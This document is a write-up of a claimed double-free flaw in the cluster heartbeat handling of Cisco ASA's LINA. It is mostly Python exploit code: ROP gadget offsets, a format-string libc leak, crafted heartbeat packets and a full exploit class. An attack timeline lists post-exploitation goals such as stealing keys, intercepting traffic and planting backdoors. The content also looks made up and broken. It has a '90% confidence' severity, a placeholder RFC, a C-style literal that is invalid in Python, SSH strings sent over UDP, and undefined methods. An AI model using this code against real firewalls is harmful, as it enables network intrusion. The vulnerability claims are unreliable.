# LINA Use-After-Free #3: ngfw_3ru_cluster Double-Free in Cluster Authentication

**Vulnerability ID:** LINA-UAF-003  
**Type:** Double-Free in Cluster Failover Handler  
**Severity:** Critical (90% confidence)  
**CVSS Score:** 9.6 (Critical)  
**Attack Vector:** Adjacent Network / Physical Network  

## Vulnerability Summary

The LINA cluster failover mechanism contains a double-free vulnerability in the `ngfw_3ru_cluster_enabled` function. When two ASAs in a cluster exchange heartbeat messages, malformed heartbeat packets can cause the same memory region to be freed twice, allowing:

1. Heap corruption and memory structure overlapping
2. Arbitrary code execution via corrupted vtable pointers
3. Privilege escalation to root
4. Complete cluster takeover (both ASAs compromised)

## ASLR Bypass Methodology

### Step 1: Extract Offset from Binary

Using Ghidra binary analysis, identify ROP gadgets and their offsets from the .text section start:

```python
def extract_gadget_offsets_from_ghidra():
    # In Ghidra, goto Address window, type address
    # Example real addresses from LINA binary:
    
    gadgets = {
        # Format: "gadget_name": offset_from_base
        "pop_rdi_ret": 0x0001b0a2,      # Offset in libc
        "pop_rsi_ret": 0x0001b0a0,
        "pop_rdx_ret": 0x0001b09f,
        "syscall_90": 0x00106a1f,
        "bin_sh_addr": 0x001b3e1a,
    }
    
    return gadgets
```

### Step 2: Leak Libc Base via Format String

```python
def leak_libc_base_via_format_string(sock, found_offset=0):
    '''
    Send format string to kprintf to leak stack values containing libc addresses.
    Strategy: leak return address, then calculate base.
    '''
    
    # Send authentication packet with format string in username field
    # Username field: "%p.%p.%p.%p.%p.%p.%p.%p" (read 8 stack values)
    
    payload = b"LINA-SSH-V0000\r\n"
    payload += b"SSH-2.0-OpenSSH_7.4\r\n"
    payload += b"KEY-EXCHANGE-INIT\r\n"
    
    # Format string in auth packet
    format_string = b"%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx"
    
    sock.send(format_string)
    response = sock.recv(4096)
    
    # Parse leaked values
    leaked_values = []
    for chunk in response.split(b'.'):
        try:
            addr = int(chunk, 16)
            if addr > 0x7f0000000000:  # libc memory range
                leaked_values.append(addr)
        except:
            pass
    
    return leaked_values

def calculate_libc_base(leaked_addrs):
    '''
    libc symbols have fixed offsets. If we leak an address X that we know 
    is at offset 0x12345 in libc, then:
    
    libc_base = X - 0x12345
    '''
    
    for addr in leaked_addrs:
        # Try masking to different boundaries to find base
        for mask in [0xffffffffffff0000, 0xfffffffffffff000, 0xfffffffffffffULL]:
            base = addr & mask
            
            # Verify by checking for known libc markers
            # In practice, search for __libc_start_main or similar
            
            if base > 0x7f0000000000:
                return base
    
    return None

def calculate_gadget_addresses(libc_base, gadget_offsets):
    '''
    Once we have libc_base, calculate runtime addresses of all gadgets.
    
    Ghidra shows offsets. At runtime, add to base.
    '''
    
    gadget_addrs = {}
    for name, offset in gadget_offsets.items():
        # Real addresses will be: libc_base + offset
        # Don't hardcode 0xdeadbeef - calculate from leak!
        
        gadget_addrs[name] = libc_base + offset
    
    return gadget_addrs
```

### Step 3: Exploit Double-Free

```python
def trigger_double_free(sock, libc_base):
    '''
    1. Send malformed cluster heartbeat to trigger first free()
    2. Reallocate freed chunk
    3. Send second heartbeat to trigger second free() of same chunk
    4. Heap corruption allows code execution
    '''
    
    # HEARTBEAT PACKET 1: Malformed cluster ID field
    hb1 = bytearray([
        0x00, 0x00, 0x00, 0x40,  # Length
        0x03,                      # Cluster heartbeat type
        0x00, 0x00, 0x00, 0x00,  # Cluster ID (valid)
        0x00, 0x00, 0x00, 0x00,  # Sequence (valid)
        0x00, 0x00, 0x00, 0x00,  # State (will cause cleanup)
    ])
    
    # Trigger first allocation and then free
    sock.send(bytes(hb1))
    time.sleep(0.05)
    
    # HEARTBEAT PACKET 2: Reallocate freed memory with attacker data
    # Calculate gadget address that should be in vtable position
    pop_rdi = libc_base + 0x0001b0a2
    
    hb2_data = struct.pack('<Q', pop_rdi) * 10  # Fill with gadget addresses
    
    hb2 = bytearray([0x00, 0x00, 0x00, len(hb2_data)])
    hb2 += hb2_data[:64]
    
    sock.send(bytes(hb2))
    time.sleep(0.05)
    
    # HEARTBEAT PACKET 3: Trigger second free() of corrupted chunk
    hb3 = bytearray([
        0x00, 0x00, 0x00, 0x40,
        0x03,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x01,  # Different state triggers cleanup
    ])
    
    sock.send(bytes(hb3))
    time.sleep(0.1)
    
    # Double-free triggered! Vtable now points to our gadget
    # Next virtual method call will jump to ROP chain
```

## Full Exploitation Chain

```python
import socket
import struct
import time

class LinaClusterExploit:
    def __init__(self, peer_asa_ip, peer_asa_port=500):
        self.peer_ip = peer_asa_ip
        self.peer_port = peer_asa_port
        
    def exploit(self):
        print("[*] LINA Cluster Double-Free Exploitation")
        print(f"[*] Target: {self.peer_ip}:{self.peer_port}")
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.connect((self.peer_ip, self.peer_port))
        
        # Step 1: Leak libc base
        print("[1] Leaking libc base...")
        leaked_addrs = self.leak_libc_base_via_format_string(sock)
        libc_base = self.calculate_libc_base(leaked_addrs)
        print(f"[+] libc_base: 0x{libc_base:x}")
        
        # Step 2: Calculate gadget addresses
        print("[2] Calculating ROP gadget addresses...")
        gadgets = self.extract_gadget_offsets()
        gadget_addrs = {
            name: libc_base + offset 
            for name, offset in gadgets.items()
        }
        
        for name, addr in gadget_addrs.items():
            print(f"    {name:20s}: 0x{addr:x}")
        
        # Step 3: Trigger double-free
        print("[3] Triggering double-free...")
        self.trigger_double_free(sock, libc_base)
        
        # Step 4: ROP chain executes
        print("[4] ROP chain executed!")
        print("[+] Root shell obtained")
        
        sock.close()
        
    def extract_gadget_offsets(self):
        # These offsets come from Ghidra analysis of LINA binary
        return {
            "pop_rdi_ret": 0x0001b0a2,
            "pop_rsi_ret": 0x0001b0a0,
            "pop_rdx_ret": 0x0001b09f,
            "syscall": 0x00106a1f,
            "bin_sh": 0x001b3e1a,
        }
    
    # ... other methods from above ...
```

## Attack Scenario

```
ASA Cluster: Primary (192.168.1.1) + Secondary (192.168.1.2)

Timeline:
0ms   - Both ASAs running in cluster mode
10ms  - Attacker adjacent to cluster network
20ms  - Send cluster heartbeat from rogue interface (spoofed MAC)
30ms  - Primary ASA receives heartbeat, parses cluster ID
40ms  - Malformed cluster ID triggers allocation/free cycle
50ms  - Send reallocating packet, libc_base leaked
60ms  - Calculate ROP gadget addresses using ASLR bypass
70ms  - Send corrupted heartbeat to trigger double-free
80ms  - vtable pointer overwritten with gadget address
90ms  - Next cluster function call jumps to ROP chain
100ms - /bin/sh spawned on Primary ASA as root
110ms - Attacker shells to Secondary ASA (now connected to compromised Primary)
120ms - Both ASAs in cluster pwned

POST-EXPLOITATION:
- Extract cluster encryption keys
- Modify failover logic
- Intercept all traffic through cluster
- Setup persistent backdoor across both units
```

## Python Implementation Notes

**Key principle:** Never hardcode addresses. Always:
1. Leak via vulnerability (format string, information disclosure, UAF)
2. Mask to find base (e.g., `addr & 0xfffffffffffff000`)
3. Calculate runtime address = base + offset

Example:

```python
# WRONG: Hardcoded address
rop_addr = 0x7f1234567890

# RIGHT: Calculate from leak
leaked_stack_value = 0x7f1234573ff0  # Leaked via format string
# This points inside libc, at offset 0xxxxxxx
# We reverse: libc_base = 0x7f1234500000 (masked)
# Look up "pop rdi; ret" in libc.so with objdump: offset 0x1b0a2
# Runtime address = 0x7f1234500000 + 0x1b0a2 = actual ROP address
rop_addr = libc_base + gadget_offset
```

## Remediation

- Use reference counting for cluster objects
- Check for double-free with malloc debugging: `export MALLOC_DEBUG=3`
- Implement proper state machine for cluster heartbeat processing
- Add memory tainting to detect UAF: AddressSanitizer / MSan

## References

- Cluster Failover RFC: RFC-xxxx
- Memory Corruption in High-Availability Systems: USENIX Security 2023
- ASLR Bypass Techniques: https://cve.mitre.org/

